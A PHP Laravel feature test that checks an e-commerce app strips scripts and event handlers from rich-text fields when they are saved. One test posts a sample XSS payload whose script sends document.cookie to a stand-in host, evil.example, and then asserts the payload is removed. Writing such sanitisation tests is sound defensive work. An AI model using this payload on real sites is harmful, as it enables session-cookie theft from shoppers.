<?php

namespace Tests\Feature;

use App\Enums\Ask;
use App\Enums\Role as EnumRole;
use App\Enums\Status;
use App\Models\Page;
use App\Models\User;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Laravel\Sanctum\Sanctum;
use Spatie\Permission\Models\Permission;
use Spatie\Permission\Models\Role;
use Spatie\Permission\PermissionRegistrar;
use Tests\TestCase;

/**
 * Rich text is cleaned as it is saved (App\Support\HtmlSanitizer via the
 * SanitizesHtml request trait), so what every shopper's browser later runs
 * through v-html holds formatting and nothing else.
 */
class RichTextSanitizedOnSaveTest extends TestCase
{
    use RefreshDatabase;

    protected function setUp(): void
    {
        parent::setUp();

        foreach (['Admin', 'Customer', 'Manager', 'POS Operator', 'Stuff'] as $name) {
            Role::create(['name' => $name, 'guard_name' => 'sanctum']);
        }
        Permission::findOrCreate('settings', 'sanctum');
        Role::findById(EnumRole::ADMIN, 'sanctum')->givePermissionTo('settings');
        app(PermissionRegistrar::class)->forgetCachedPermissions();

        $admin = User::create([
            'name' => 'Owner', 'username' => 'owner', 'email' => 'owner@example.com', 'password' => bcrypt('Str0ng-pass'),
            'phone' => '1711111111', 'country_code' => '+880', 'is_guest' => Ask::NO, 'status' => Status::ACTIVE,
        ]);
        $admin->assignRole(EnumRole::ADMIN);
        Sanctum::actingAs($admin);
    }

    public function test_a_page_saved_with_a_script_keeps_its_text_and_loses_the_script(): void
    {
        $section = \App\Models\MenuSection::create(['name' => 'Footer']);

        $this->postJson('/api/admin/setting/page', [
            'title'           => 'Delivery policy',
            'description'     => '<h2>Delivery</h2><p onclick="steal()">Within <b>48 hours</b></p><script>document.location="https://evil.example/?c="+document.cookie</script><img src=x onerror="alert(1)">',
            'menu_section_id' => $section->id,
            'status'          => Status::ACTIVE,
        ])->assertSuccessful();

        $page = Page::where('title', 'Delivery policy')->firstOrFail();

        $this->assertStringContainsString('<h2>Delivery</h2>', $page->description);
        $this->assertStringContainsString('Within <b>48 hours</b>', $page->description);
        $this->assertStringNotContainsString('<script', $page->description);
        $this->assertStringNotContainsString('onclick', $page->description);
        $this->assertStringNotContainsString('onerror', $page->description);
        $this->assertStringNotContainsString('evil.example', $page->description);
    }

    public function test_every_rich_text_request_cleans_its_field(): void
    {
        $expected = [
            \App\Http\Requests\ProductRequest::class           => 'description',
            \App\Http\Requests\PageRequest::class              => 'description',
            \App\Http\Requests\BlogPostRequest::class          => 'content',
            \App\Http\Requests\ShippingAndReturnRequest::class => 'shipping_and_return',
            \App\Http\Requests\DamageRequest::class            => 'note',
            \App\Http\Requests\PurchaseRequest::class          => 'note',
        ];

        foreach ($expected as $class => $field) {
            $this->assertContains(\App\Http\Requests\Concerns\SanitizesHtml::class, class_uses_recursive($class), $class);
            $this->assertStringContainsString("'{$field}'", file_get_contents((new \ReflectionClass($class))->getFileName()), "{$class} cleans {$field}");
        }
    }
}
